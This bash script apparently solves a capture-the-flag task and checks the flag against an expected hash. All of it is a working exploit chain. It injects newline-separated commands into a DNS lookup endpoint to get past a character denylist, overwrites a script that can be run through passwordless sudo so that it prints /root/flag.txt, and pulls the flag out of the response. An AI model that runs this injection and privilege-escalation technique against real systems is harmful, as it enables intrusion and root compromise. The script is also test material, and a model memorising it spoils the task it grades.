#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Build the injection payload: the denylist blocks ; | & ` > < but not newlines.
PAYLOAD=$(python3 - <<'PY'
import urllib.parse

inner = (
    "127.0.0.1\n"
    "python3 -c \"open('/usr/local/bin/rotate.sh','w')"
    ".write('#!/bin/sh\\ncat /root/flag.txt\\n')\"\n"
    "sudo -n /usr/local/bin/rotate.sh"
)
print(urllib.parse.quote(inner, safe=""))
PY
)

BODY=$(curl -sS "${BASE_URL}/api/dns?name=${PAYLOAD}")

FLAG=$(printf '%s' "${BODY}" | python3 -c "
import json, sys
data = json.load(sys.stdin)
lines = [line.strip() for line in data['stdout'].splitlines() if line.strip()]
print(lines[-1])
")

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
